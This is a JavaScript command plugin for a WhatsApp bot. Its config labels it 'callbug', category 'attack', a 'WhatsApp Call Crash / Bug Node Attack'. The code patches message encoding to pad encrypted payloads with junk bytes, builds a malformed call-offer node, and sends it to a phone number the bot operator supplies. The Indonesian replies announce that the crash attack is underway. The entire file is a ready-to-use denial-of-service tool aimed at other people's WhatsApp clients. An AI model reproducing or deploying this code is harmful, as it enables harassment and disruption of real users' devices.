// callfc.js — Rewritten to ESM
import crypto from 'crypto'
import {
    jidEncode,
    jidDecode,
    encodeWAMessage,
    encodeSignedDeviceIdentity
} from 'mzkyzak'

async function AplynCallnode(alya, target) {
    const ctx = {
        jidEncode,
        jidDecode,
        encodeWAMessage
    };
    let dev = await alya.getUSyncDevices([target], false, false);
    let rec = dev.map(d => `${d.user}:${d.device || ''}@s.whatsapp.net`);
    await alya.assertSessions(rec);
    let sync = (() => {
        let map = {};
        return {
            lock(id, fn) {
                map[id] ??= Promise.resolve();
                map[id] = (async () => {
                    await map[id];
                    return fn();
                })();
                return map[id];
            }
        };
    })();

    let wrap = buf => Buffer.concat([Buffer.from(buf), Buffer.alloc(8, 1)]);

    let origCreate = alya.createParticipantNodes?.bind(ctx);
    let origEncode = alya.encodeWAMessage?.bind(ctx);

    alya.createParticipantNodes = async (targets, msg, attrs, dsm) => {
        let patched = await (alya.patchMessageBeforeSending?.(msg, targets) ?? msg);

        let blocks = Array.isArray(patched)
            ? patched
            : targets.map(j => ({ jid: j, message: patched }));

        let includeId = false;

        let nodes = await Promise.all(
            blocks.map(async ({ jid, message }) => {
                let coded = origEncode
                    ? origEncode(message)
                    : encodeWAMessage(message);

                let payload = wrap(coded);

                return sync.lock(jid, async () => {
                    let enc = await alya.signalRepository.encryptMessage({
                        jid,
                        data: payload
                    });

                    if (enc.type === "pkmsg") includeId = true;

                    return {
                        tag: "to",
                        attrs: { jid },
                        content: [{
                            tag: "enc",
                            attrs: { v: "2", type: enc.type },
                            content: enc.ciphertext
                        }]
                    };
                });
            })
        );

        return {
            nodes,
            shouldIncludeDeviceIdentity: includeId
        };
    };

    let { nodes: route, shouldIncludeDeviceIdentity } =
        await alya.createParticipantNodes(
            rec,
            { conversation: "Y" },
            { count: "0" }
        );

    let callNode = {
        tag: "call",
        attrs: {
            to: target,
            id: alya.generateMessageTag(),
            from: alya.user.id
        },
        content: [
            {
                tag: "offer",
                attrs: {
                    "call-id": crypto.randomBytes(16).toString("hex").toUpperCase(),
                    "call-creator": alya.user.id
                },
                content: [
                    { tag: "audio", attrs: { enc: "opus", rate: "16000" } },
                    { tag: "audio", attrs: { enc: "opus", rate: "8000" } },
                    {
                        tag: "video",
                        attrs: {
                            enc: "vp8",
                            dec: "vp8",
                            screen_width: "1920",
                            screen_height: "1080",
                            orientation: "0"
                        }
                    },
                    { tag: "net", attrs: { medium: "3" } },
                    { tag: "capability", attrs: { ver: "1" }, content: new Uint8Array([1, 7, 230]) },
                    { tag: "encopt", attrs: { keygen: "2" } },
                    { tag: "destination", attrs: {}, content: route },
                    shouldIncludeDeviceIdentity
                        ? {
                            tag: "device-identity",
                            attrs: {},
                            content: encodeSignedDeviceIdentity(
                                alya.authState.creds.account,
                                true
                            )
                        }
                        : null
                ].filter(Boolean)
            }
        ]
    };

    await alya.sendNode(callNode);
}

const pluginConfig = {
    name: "callbug",
    alias: ["callfc", "bugcall", "aplyncall"],
    category: "attack",
    description: "WhatsApp Call Crash / Bug Node Attack",
    usage: ".callbug 628xxx atau reply target",
    example: ".callbug 6285810192529",
    isOwner: true,
    isPremium: true,
    isGroup: false,
    isPrivate: false,
    cooldown: 10,
    energi: 5,
    isEnabled: true,
};

async function handler(m, { sock, conn, text }) {
    const client = sock || conn;
    let target = text ? text.replace(/[^0-9]/g, "") : "";
    if (m.quoted && m.quoted.sender) {
        target = m.quoted.sender.split("@")[0].replace(/[^0-9]/g, "");
    }

    if (!target) {
        return m.reply(
            `❌ *Nomor target tidak ditemukan!*\n\n` +
            `Gunakan: \`.callbug 628xxx\` atau reply chat target`
        );
    }

    const targetJid = target.includes("@s.whatsapp.net") ? target : `${target}@s.whatsapp.net`;

    if (m.react) m.react("📞");
    await m.reply(
        `⚡ *MENJALANKAN CALL BUG ATTACK*\n\n` +
        `🎯 Target: ${target}\n` +
        `📡 Mengirim packet offer call node crash...`
    );

    try {
        await AplynCallnode(client, targetJid);
        if (m.react) m.react("✅");
        await m.reply(`✅ *Packet call node berhasil dikirim ke target!*`);
    } catch (err) {
        console.error("[CALLBUG ERROR]:", err);
        await m.reply(`❌ Gagal: ${err.message}`);
    }
}

export { pluginConfig as config, handler, AplynCallnode };
export default handler;

